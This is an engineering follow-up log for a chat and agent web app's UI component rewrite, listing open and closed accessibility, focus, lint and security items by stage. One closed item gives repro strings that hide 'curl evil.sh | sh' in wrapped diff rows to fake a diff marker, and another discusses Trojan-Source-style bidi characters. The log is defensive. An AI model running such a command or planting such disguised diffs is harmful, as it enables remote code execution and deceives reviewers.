- **Bidi-override and invisible characters display as-is in three `CodeBlock` surfaces** (Trojan-Source-style reordering), as before S7b-1: BundleDiffView (an untrusted share an admin approves into the org catalog), AgentFiles' plain-text file bodies, and ArtifactPreview's text (the public share page included). Tool input does not: `wireRequest` (`packages/channel-web/src/server/routes-workspace.ts`) fences it with `fenceBlock` (`packages/channel-web/src/lib/fence-line.ts`), which spells each such character as a visible `\uXXXX`, and fences the tool name with `fenceLine`, which turns them into spaces. `CodeBlock` keeps every row's diff marker, but a card should decide whether those three surfaces show these characters visibly, the bundle diff first. (Corrected in the S7b-1 review: this line first named tool input.)
- **Markdown keeps its private fenced-code block.** Fold it into `CodeBlock` if a third shape appears.
- **A focused bounded `CodeBlock` is a bare `pre[tabindex=0]`,** like Markdown's scroll box: no name or role announces it.
- **Raw `<code>` is still allowed,** until its last caller moves (AgentConversation's `Detail` moved in S7b-2, bits.tsx S7b-5, SkillsAppStore and AgentSlackBot S8 (S5b-2b merged without moving them), LegacyConnectorEditDialog S6b, admin/SlackTab S8).
- **Screen readers and diff markers:** whether `+ `/`- ` are announced depends on punctuation settings; check once in VoiceOver and, if needed, wrap rows in `ins`/`del`.
- **CLOSED in S7b-1 (review): a wrapped diff row could fake a marker.** Only a row's first line starts with its marker, nothing scrolls sideways, and spaces push any text onto the next line. Repro: an added line `"# just a note" + 300 spaces + "  curl evil.sh | sh"` drew its second line as `curl evil.sh | sh`, in the marker column, with only the tint to tell it from an unchanged row; a removed line `"x" + 300 spaces + "+ curl evil.sh | sh"` drew a second line whose `+` sat exactly where an added row's marker does (x = 4px). In BundleDiffView that is an admin approving an untrusted share into the org catalog. Now every changed row has a rail down its whole height (a 2px start border: solid added, dashed removed, none unchanged; forced colours keep it), and every row hangs its wrapped lines under its text (`ax-ps-diff-row`, `ax-indent-diff-row`), so no wrapped character sits in the marker column. Pinned by `components-codeblock--diff-wrapped-rows: a wrapped row never fakes a marker` in `stories.spec.ts` (every line of a row inside its railed box, each wrapped line at or past the text column, at 800px and 390px, and under forced colours) and by the per-kind class test in `code-block.test.tsx`. Was: **A wrapped diff row has no hanging indent,** so its continuation is marked by colour only.
- **Two composites-css guards still read classes per literal** (the transition-duration guard and the "compiles every ax- class" scan), so they miss `+`-joined strings in composites.
- **`useTabStopWhileScrolling` observes every child span** of a bounded `lines` block (up to 500); harmless, kept because a font swap can make an exactly-fitting block overflow without the `pre` resizing.
- **Lookbehind CI gap:** a PR that touches only channel-web doesn't run the `ui` package's lookbehind scan of channel-web (the scan reads channel-web's source, but only `ui` runs it). Close it with a root eslint `no-restricted-syntax` rule that bans lookbehind in regex literals and in `new RegExp("...")`: selectors `Literal[regex.pattern=/\(\?<[=!]/]` and `NewExpression[callee.name="RegExp"] > Literal[value=/\(\?<[=!]/]`. Keep the scan as the backstop (it also reads strings built another way).
- **`useTabStopWhileScrolling`'s focus hold can leave a stale Tab stop** if `enabled` flips while the box is focused, or if focus leaves without a `blur` event. Not reachable today: every caller's `bounded` is static. Fix: on attach, sync `focused` from `document.activeElement`, and clear it when `enabled` goes false.
- **`codeRows(text, max)` + `codeRowCount` put the cap loop on callers.** Consider one `capCodeLines(lines, max) -> { lines, hidden }` export, so a caller can't count one way and cap another.
- **`DiffWrappedRows` story:** add an unchanged row that forges `+ ` and an added row that forges `- ` on wrapped lines. Stories run in Chromium only; the S7b-1 reviewer's probe covered WebKit and Firefox too (WebKit RTL rects need 1px of tolerance).
- **CodeBlock `BASE` should set `ax-text-start`,** so an ancestor's `text-center` can't move markers off the marker column (the rail still holds either way).
- **Markdown's fenced and inline code lack `translate="no"`,** which `CodeBlock` sets so a page translator can't rewrite a command.
- **The hiding guard is a pair:** `hidingParts` (channel-web `src/test-utils/hides-content.ts`) and the `CLIPS` copy in `packages/ui/src/__tests__/code-block.test.tsx`. Keep the two lists the same, or move one into a shared test util the day a third test needs it.

## S7b-2 follow-ups

- MemoryUsedChip names its row landing (`role="group"`) and its Fix button from the memory value (`aria-label`). S7b-3's package landing could name the row by its text node instead. (S7b-3 shipped `Text landing` but left this landing. `MemoryCorrection` finds memory landings by `data-memory-row` across MemoryUsedChip, LearnedInChat and FactsMemory, so moving one needs a ref-based lookup first.)
- (Done in S7b-5: `Disclosure` gained a controlled `open`, a `heading` and a `note`.) `Disclosure` has no controlled mode, no `defaultOpen` and no kept-mounted content. LearnedInChat, TasksPage and ModelCatalogPane need the controlled mode (S7b-5). TodayTaskGroup's toggle isn't a disclosure (S7b-5 plan), so no caller needs `defaultOpen` or kept-mounted content yet; the editors (S6b) add what they need.
- Below md, the summary button is 44px tall (the package's touch target), so an opened activity rail is taller on phones.
- `hidingParts` can't see `ax-text-working`'s transparent fill. The band paints through the glyphs, so it isn't a hiding class: don't add it.
- Task 6 found SIX attribute sinks removed, not five: the `title`s on StepRow, GroupRow and the Activity title, the summary row's `li[title]` and mark `aria-label`, and `Detail`'s `code[title]`.
- The shimmer's animation is gated by `motion-safe` only (not forced-colours or `@supports`), and printing mid-turn prints the working words transparent (parity with the old shimmer).
- `MemoryUsedScope` has no composite test of its own (covered via the MemoryUsedChip tests).
- The walk lost nothing: 12 same, 4 look-only, 3 better. The look-only items are the band's implementation, a focus outline in place of a box-shadow ring, and the diamond in place of the hand on a held title.
- The walk didn't exercise three things:
  - the published-file icon (no artifact turn was run);
  - "Thinking…" under a message in reduced motion (it never stalled long enough; it uses the same component and class as the status row, which was plain in both builds);
  - the fix appearing in "What I learned in this chat" (S7b-5's rail). (S7b-5's walk, W6, covered the rail; see S7b-5 follow-ups.)
- axe, in both builds: `label-content-name-mismatch` on the agent-switcher button. It is outside the panel and predates S7b-2.

## S7b-3 follow-ups

- **TASK-1321: a retry after a failed answer leaves focus on `<body>` when it succeeds.** Pre-existing on main, found in Task 8. The click arms and clears the notice; the key moves from `notice:…` to the `open:…` fallback, so the armed effect fires on the null ref (the notice has unmounted), focuses nothing and disarms, and the receipt's key finds nothing armed. The card has it; the row builds the same fallback key, so by reading it does too.
- **TASK-1322: "Edit first" drops the cause of its first error.**
- **TASK-1318: link-form `Button`.** `Button` has no link form, so DecisionRow's "Open task" stays a shadcn `Button asChild` with an `a`. The Today row says "Open task" where the thread says "Open {agent}"; settle the pair with the link form.
- **MemoryUsedChip's landing stays** (see S7b-2 above): `MemoryCorrection` needs a ref-based lookup before `data-memory-row` can go.
- **The request block's scroll note** (S7b-1 above) waits for a card of its own, since `CodeBlock` would add words to the block.
- **Done in S7b-4.** **TodayView's "Your queue" region** had no owner yet. It is S7b-4's, with the thread grants region (one composite can serve both).
- **The Today row's body has no inset.** `ListRow`'s `below` adds none, so the body starts at the list's edge. A package inset for `below` would fix it. If the walk finds the old 660px reading width missed, the preset's `width.content` (680px) is the token. GrantRow's body takes `ListRow`'s expandable inset in its `GrantScope` composite (S7b-4); DecisionRow's is still flush.
- **The task preview body wraps now.** The Today row's preview never overflowed before, so this is a change with no known bug behind it.
- **The task prose box is not a Tab stop when it overflows.** The package's `useTabStopWhileScrolling` (`packages/ui/src/internal/scroll-stop.ts`, used by `CodeBlock` and `Markdown`) is the pattern. Promote a bounded prose block to the package when a second caller appears.
- **Done in S7b-4 (re-pinned with `composerAnnouncer()`, no wrapper).** **`Announcer` carries no `data-*`.** S7b-4's `composer-announcer` test id needs the same re-pin `data-consent-said` got here, or a wrapper.
- **`DecisionScope` and `TaskProseBox` have no composite tests of their own,** like `MemoryUsedScope`; the decision tests cover them.
- **`theme-contrast.test.ts` still narrates `ApprovalCard`'s retired `bg-warning-soft/40` tint.** The package's contrast test now measures every pair the card paints, so a hygiene card can cut that section down to its guard.
- The walk (30 rows) lost nothing: 19 same, 6 look-only, 5 better, 0 lost. The report is kept locally under `~/ax-ui-eval` and isn't committed.
- The walk didn't exercise:
  - Always Allow;
  - "Ask for this version" (by rule);
  - the row-level "Open task" link (neither build drew one);
  - axe and reduced motion.

## S7b-4 follow-ups

- **Consent buttons on package `busy`.** ApprovalCard, DecisionRow and GrantRow move together, with a live region for the progress. Today "Allowing…" shows on "Just this once" whichever host button was pressed; update the `GrantRow.test.tsx` quirk pin when this lands.
- **A package inset for `ListRow`'s `below`.** Then `GrantScope` drops its padding, and DecisionRow's flush body, which may clip its buttons' outline in Today's flush `Card`, gets the inset.
- **The fold row still uses the shadcn `Separator`,** because the package `Divider` can't grow inside a row. A `Divider` label, or S8.
- **The grants box caps at `min(40vh, 320px)`,** the composer's height (was 50vh), and lost `scrollbar-gutter: stable`. The walk measured 450px to 320px at 1440x900 (422 to 320 at 390) and found every answer button reachable by Tab and by scrolling in both builds, so no preset token is needed now. Add one if the cap ever proves too low.
- **TASK-1323: the expired approvals read's "Sign in" swallows a failed start** (TASK-288's rule): it is a console warning only, where Today's `SignInAgainButton` says so. Share the failure handling once `SignInAgainButton` is on package parts.
- **TASK-1324: the password `TextField` lets React copy the typed secret into the input's `value` attribute.** Pre-existing.
- **TASK-1325: a stalled grant's sentence takes focus while scrolled out of view** in the thread's grants box. Pre-existing in both builds, measured in the walk.
- **`HomeComposer.test.tsx` still uses the old `!classList.contains('sr-only')` idiom.** Re-pin it when HomeComposer moves.
- **Notice `action` buttons gain `aria-describedby` pointing at the notice words** (the expired "Sign in", the failed "Try again"). Harmless; noted.
- The walk (34 rows) lost nothing: 23 same, 4 look-only, 7 better (including the two deliberate changes: hosts and the account in no `title`, and the note's busy Stop), 0 lost. The report is kept locally under `~/ax-ui-eval` and isn't committed.
- The walk didn't exercise:
  - the session-expired "Sign in" notice in the live app (any 401 trips the app-wide session latch first; `AgentConversationApprovalsRead.test.tsx` pins it);
  - the "site not kept" toast copy;
  - axe and reduced motion.

## S6b-1 follow-ups

- **CLOSED in S6b-2:** **FormDialog trigger mode has no product caller yet.** Its first caller is the workspace ConnectorsTab's "See everything it can do".
- **CLOSED in S6b-2:** **The workspace `ConnectorsTab` view dialog is still on the shadcn `Dialog`.** It waited for S7b-5, which shipped (#1318) without moving it; it is a view-only `FormDialog` now (S6b-2, or its own small PR). A view-only `FormDialog` ("Done").
- **`ShareConfirmDialog` waits for S6b-3.**
- **The bundle diff is 680px wide (was 896px).** If the walk finds it cramped, a fourth size on `width.wide` is the token.
- **"Go back" (save impact) and "Keep address" (webhook) are now "Cancel".** No dialog has an X button; Escape, overlay, Cancel and Done close.
- **Picture dialog keeps a previous request failure until the next submit.** Clearing it needs a shell "clear failure" API, if wanted.
- **Walk findings:** any "lost" or "look-only" findings go here once the walk runs.

## S7b-5 follow-ups

- **TodayTaskGroup's Reply / Not yet.** It isn't a disclosure. The recipe that reproduces today exactly: package `Button` gains `aria-expanded`/`aria-controls` (as `IconButton` has), `TaskReplyBox` takes an `id` for its `Form`, and the box gets `formHidden={!open}` in both modes. TaskPage's Reopen and Not yet share the shape. Do it with the block move (`:50`), or in S8. **Closed by S6b-4.**
- **ConnectorToolPermissions' `ToggleGroup` `aria-label={`Permission for ${title}`}`** puts a tool's title in an attribute. Use a package `RadioGroup` or hidden words (S6b, with RemoteMcpConnectorForm).
- **The rail's trust line** (`bits.tsx` PermissionLine/GrantLine raw rows) holds a long `who` at its min-content width. The row moves to package parts (S8), along with the rest of bits.tsx.
- **Combobox and Menu** cap at `ax-max-w-narrow` (360px), wider than a 320px viewport. `ax-max-w-popover` fits.
- **`icon-button-triggers.test.tsx`** moves to the package Popover when TaskFinishDate does (S6b). **Closed by S6b-4.**
- **The bans still waiting:** the shadcn `popover` and `collapsible` bans are closed by S6b-4. The raw `code` ban is still open: `'code'` is not in the `no-raw-elements` list. Raw `<code>` remains in SkillsAppStore, AgentSlackBot and admin/SlackTab (S8). LegacyConnectorEditDialog is gone (it became GeneralConnectorForm in S6b-3c, which has no raw `code`).
- **TASK-1326: a denied tool's description popover says "can run on its own".** `hold?: boolean` can't express deny. Pre-existing.
- **TASK-1327: `InsetBlock` draws no box on overlays in dark,** and the third-party quote in `Popover` isn't set apart by an edge. The Popover stories' `TheirWords` fixture still draws the description as body text and our two lines as meta, with no "Their words" region; make it match `TheirDescription` when the TASK-1327 screenshots are retaken.
  - Also from the S7b-5 round-3 review: under forced colours (Windows High Contrast) the inset's fill is repainted to Canvas and `fg`/`fg-muted` both become CanvasText, so the box and the type difference vanish in both themes; give `InsetBlock` an edge forced colours keeps (a 1px transparent border shows as CanvasText). And spot-check VoiceOver and NVDA for an announcement when leaving the "Their words" region; if none, nest a `<blockquote>` inside it to bring back the end-of-quote announcement.
- **TASK-1328: the `Disclosure` summary is 18px tall on desktop.** Check WCAG 2.5.8 for the S7b-5 callers. The walk measured the task page and model catalog toggles at 18px vs 28-36px before, and the provider toggles at text width, not the full row.
- **The package `Popover`'s `'aria-label'` prop accepts any string;** only a doc comment keeps third-party text out. S6b's TaskFinishDate and TaskForm must not interpolate task titles into it. Consider a lint guard. **Closed by S6b-4.**
- **Tab and Shift+Tab do nothing inside a text-only `Popover`** (Radix FocusScope loop; Escape exits). Unchanged from shadcn; pinned.
- **Mouse-wheel scrolling a long connector-form popover inside the modal editor doesn't scroll in either build** (Radix modal scroll lock). Pre-existing.
- **Pre-existing in both builds (walk):** the rail's trust-sentence row overflows with a 60-char unbroken `who`, and memory rows put their text in an `aria-label` (`LearnedInChat.tsx`, `MemoryUsedChip.tsx`).
- **"N earlier" (TaskUpdates, Run history) now resets to closed if its list empties and refills** (the state lives inside `Disclosure`). Harmless.
- **Walk result:** 29 rows: 14 same, 9 look-only, 2 better, 3 deliberate, 1 lost at `2f240db0d` (the vendor description as full-colour body text), fixed in two review rounds. Round 1 (`c2599b2db`) made their words quieter (muted meta), but that was the type our two lines around them already had, so nothing in the type set them apart. Round 2 (`c5ab5f959`) made our two lines louder (body) and put their words in a region named "Their words". In dark the inset still draws no box (TASK-1327). The report is kept locally, not committed. Better: a short-viewport popover now fits and scrolls; a 120-char provider name wraps instead of clipping. Not exercised: inline-closed LearnedInChat (the app mounts it as a panel; unit-tested), axe, real devices.

## S6b-2 follow-ups

- **AgentView's rail Sheet** is the last shadcn `sheet` importer. S6b-4's sheet ban needs a package home for it. **Closed by S6b-4.**
- **There is no unsaved-changes guard yet.** Leaving a settings page, or switching AgentSettings sections, with a draft drops it without asking; only ModelsTab has `beforeunload`. S6b-3's guard should cover every `SaveBar` page.
- **On the global Skills page,** Installed rows don't offer "Edit workspace skill" to an admin; the agent page does. Parity was kept in S6b-2.
- **Usage limits are edited inside inline expands,** and so is Branding's Dark logo. Rule 4 says an expand is for reading. Both are pre-existing.
- **"Advanced" is a `Disclosure` summary,** 18px tall on desktop (TASK-1328).
- **Walk findings:** any "lost" or "look-only" findings go here once the walk runs.
- **Per-section save bars can scroll out of view.** Storage limits, Usage limits, Agent Instructions, Advanced limits and the agent's Skills section each save on their own, so each bar sits inside its section. On a long page, that bar can scroll off-screen while its draft is unsaved. Consider one page-level bar, or an indicator.
- **Security.** Turning off the last sign-in method is blocked only in the browser. If a switch-off lands on the server but its response is lost (for example, a proxy timeout), the page still shows that method on. Switching off the other method then goes through with no "Turn off the only way to sign in?". The server (auth-better) has no last-method guard. Add one there: refuse to disable or remove the last enabled method.
- **Removing the last enabled sign-in method** asks only "Remove provider?". It never warns that it is the only way to sign in. This predates S6b-2.
- **A sign-in method's Client ID** is now on its row and clamps to two lines. A long Google client ID can be cut visually on a phone. The full text stays available to screen readers. Check it in the walk.
- **"Remove from this agent"** on a skill row leaves focus on the page body. This predates S6b-2.
- **On Storage limits, collapsing a row with an unsaved draft** may drop the draft. This predates S6b-2.
- **The Advanced limit fields** stay editable while their save runs, by choice. A value typed during the save keeps the bar up (it is compared with what was sent), so nothing is dropped. Disabling the fields would also drop focus mid-typing.

## S6b-3a follow-ups

- **`ConfirmAction` has `role="dialog"`,** so the "Discard unsaved changes?" question is not an `alertdialog`. Making it one means changing the shared shell for every confirm (`packages/ui`). Ruling R4.
- **`SaveBar`'s `warning` has no live announcement.** Someone who saves with Enter from a field never hears it (`packages/ui` `SaveBar`).
- **`app-history` listeners hear a path argument,** while `useAppPath` reads `location.pathname`. It also doesn't hear a bare `replaceState` writer until the next render (`lib/app-history.ts`).
- **Back guarding relies on an import side effect** in `app-history`. A guard with no `LeaveGuardHost` mounted (the first-run branch) parks a pending move forever.
- **Programmatic navigation asks when guarded** (deleted-agent redirect, kickoff, tab replace). Decide `force` per caller (`lib/app-history.ts` callers).
- **`goBack()` assumes the previous entry is `returnTo`.** It can disagree with the label after a Settings tab click or a `replacePath` opener (`EditorPage.tsx`).
- **`EditorPage` loose ends:** modified-click is untested; the target is read every render; focus runs on mount only; `backLabelFor` hard-codes "routines" for non-Settings kinds; `exitsFor` is rebuilt per click (`EditorPage.tsx`).
- **`exitsFor`'s default stays alive in the back link** (`EditorPage.tsx`), **`lastExit` is not reset** (`EditorPage.test.tsx`), **and a schema parse sits in a `.then`** (`DefaultRoutineEditorPage.tsx`).
- **`EditorPage`'s exit focus looks for `header h1`,** the shape every package page frame renders (`PageHeader`). That skips the full-screen loading page's h1, which is gone a moment later. A destination whose title isn't in a `<header>` gets no exit focus (it stays on `<body>`) (`EditorPage.tsx`).
- **`openedFrom` rides along every chain of `returnTo` entries,** not only Settings', though only Settings' close reads it (`lib/app-history.ts`).
- **The defaults editor now has `onReload`** (for R8's Discard), so a revision conflict there would also offer "Reload and discard my changes". The defaults API doesn't report one today (`DefaultRoutineEditorPage.tsx`).
- **Slack landing calls `replacePath` inside a `useState` initializer** (safe). It would read cleaner in App's session callback before `setMode` (`App.tsx`).
- **`lib/settings-route.ts` imports `ADMIN_PAGES` and `ADMIN_ONLY_TABS` from components,** and `RoutinesTab` repeats the `RoutineCategory` list. Export a guard from `settings-route`.
- **No App test** for a category push and reload. A Settings opened from a link doesn't assert focus on close (`App.test.tsx`).
- **`TASK_LOAD_COPY` is exported from the `TaskPage` module,** and an unreadable routine (404) offers a futile "Try again". The second predates 3a.
- **No test for Discard's focus return** on the task page (`TaskEditorPage.test.tsx`).
- **The agent-name fallback "This agent"** shows on a reloaded routine editor until the agent store loads (`RoutineEditorPage.tsx`).
- **Walk findings:** any "lost" or "look-only" findings go here once S6-walk runs.

## S6b-3b follow-ups

- **The app-grant tool checklist lost its list semantics.** The package has no checkbox-list part and `as` and `className` are banned, so screen readers no longer hear "list, N items" there. Add a package checklist (`AppGrantEditor.tsx`).
- **The agents list captions show no team or model names.** The teams and models reads stay with the editor, so the list stays one round trip. Names that used to appear after a form had been opened once are gone (`AgentForm.tsx`). `agentCaption`'s `teams` and `models` parameters are now unused in production: `AgentForm` passes `null, null`, and only `agent-caption.test.ts` passes real lists. Either read them for the list again or drop the parameters.
- **The sharing picker's error stays until the next Save.** It used to clear on edit. `FormDialog` owns the error, and a per-caller clear would bring back caller error state (`AudienceDialog.tsx`).
- **The app-grant tests:** the gone-row test is coupled to `parentElement`, and the double-press test doesn't press Enter (`AppGrantEditor.test.tsx`).
- **Skill editor tests:** the double-press tests use two clicks, not a submit; the agent Create test doesn't assert the list refreshes. `writeOf` stringifies on every render (`SkillForm`).
- **`RoutedAdminShell`'s `onNavigate` skips `leaveThen` and `pushPath`.** Document it or fix it (`routed-admin-shell.tsx`).
- **Two agent-editor race tests no longer test races,** and an order-only tool change still shows the save bar. The AdminShell absence test waits a fixed 20 ms.
- **After a landed agent save with dirty skill attachments, a question follows.** Only the form's own guard is released (and only when nothing was typed while the save was out), so those edits still ask (the price of call 4).
- **Promote:** the draft is held twice (loader and page), so a retry shows a stale description; there is no late-promote test; `setBusy` runs in a `finally` after `done`; one block is mis-indented; a `getAdminAgent` mock is unexplained (`PromoteSkillPage`).
- **Walk findings:** any "lost" or "look-only" findings go here once S6-walk runs.

## S6b-3c follow-ups

- **The directory's remembered search outlives sign-out.** `rememberedDirectoryQuery` is never cleared when the admin signs out. It is the admin's own search text, held in memory only.
- **`RoutedConnectorsTab` copies `AdminShell`'s route mapping.** The `AdminShell` suite covers the real one. Comment wrap in the same file.
- **A stale `leaveThen` after unmount can release another page's guard.** It is the pattern 3b inherited, and `AgentEditorPage` was off-limits (`ConnectorEditorPage.tsx`).
- **A held directory listing is never cleared in production.** `forgetListing` runs only in tests, so Forward can reopen a stale listing.
- **`GeneralConnectorForm` has a few mis-indented blocks** (around lines 294, 486, 543, 553, 584 and 595).
- **`ConnectorFormProps` allows `isNew: false` with no connector.** Make the type say it can't.
- **The general-form suites mount the form directly,** not through `RoutedAdminShell`. The page wiring is covered in `ConnectorEditorPage.test`. An MCP-server fixture would route to the remote form, so this stays.
- **"Add header" lost its `aria-invalid`.** The package `Button` doesn't carry it (`RemoteMcpConnectorForm`).
- **Step two's focus has no target when the tools read gets a 403.**
- **Two `aria-label`s stay on the remote form** (around lines 1009 and 1166), and the directory's "Back to connectors" keeps its `aria-label` (`ConnectorDirectory`). Move them to text nodes.
- **Discard with only newly discovered hosts pending leaves the bar up.** The hosts are still unsaved, the same price the plan accepted for pending suggestions. It can look like Discard did nothing.
- **`newHosts` compares hosts case-sensitively.** A case-only difference from the server shows a Save bar that does nothing useful.
- **An edit page can't be saved with nothing changed,** except when the server names new hosts (that shows Save). The old dialog always had a Save button.
- **After a partial save, the bar stays** (even after Discard) until the cleared key or secret is entered again. The guard is not on.
- **Focus after an editor closes lands on the destination page's title,** not on the control that opened it.
- **Walk findings:** any "lost" or "look-only" findings go here once S6-walk runs.

## S6b-4 follow-ups

- **T1-m2 (closed in the final-review fix wave):** a TodayTaskGroup test now pins it. Collapsed after a sent Not yet, the form `aria-controls` names is hidden, and the status sits outside it, visible and still the live region.
- **T2-m1 and C1 (closed in the final-review fix wave):** this was worse than the surface case first logged. Every Escape from the finish date field dropped focus to `<body>` in a real browser, the stuck-refusal case included:
  - Radix closes the popover from a document capture listener. React 19 commits that update in the microtask after the listener, before React's own root listener runs, so the form's `onKeyDown` (which held the Escape focus rule) never ran.
  - jsdom runs no microtask between the two listeners, so the tests passed anyway.
  - The fix: the anchored form's `onOpenChange(open, reason)` carries `'escape'` or `'outside'`, and TaskFinishDate's `dismiss(reason)` runs its Escape focus rules on `'escape'`. The form-level handler is gone.
  - Proved in Chromium against the real component (Escape, Escape from the dialog surface, and Escape with a refusal all hand focus back; a click outside still leaves focus where it put it). Pinned by jsdom tests that send Escape to the dialog surface, and by a story spec.
- **T2-m3:** the Enter and Space keydowns in the moved disabled-trigger test (`icon-button-triggers`, now in the package) can't fail, since a keydown on a button never opens it by itself.
- **T2-m4 (closed in the final-review fix wave):** the exported `Popover` JSDoc now describes both forms, the anchored one's Escape, close reason, `locked`, `returnFocus` and `initialFocus` included.
- **T3-m2:** on Safari and iOS a clicked button isn't focused, so the opener the sheet captures is `<body>`. Not a regression (the shadcn sheet had the same gap); check on the real-device walk.
- **`use-opener-restore.ts`** had no callers left after the ban, so S6b-4 deleted it; the comments that named it now point at the package's `opener.ts`.
- **Look-only changes, to check in S6-walk:** TodayTaskGroup's reply indent; the SettingChip pill loses its chevron and its red border when invalid (the error stays in its description); the compact sheet is the narrow width (360px, was 320px), and the artifact viewer's wide sheet is the `sheet-wide` width (the viewport less 24px); both are capped at `sheet-wide`, so a strip of the page shows beside them, as the old sheet's cap did; the sheet no longer slides in.
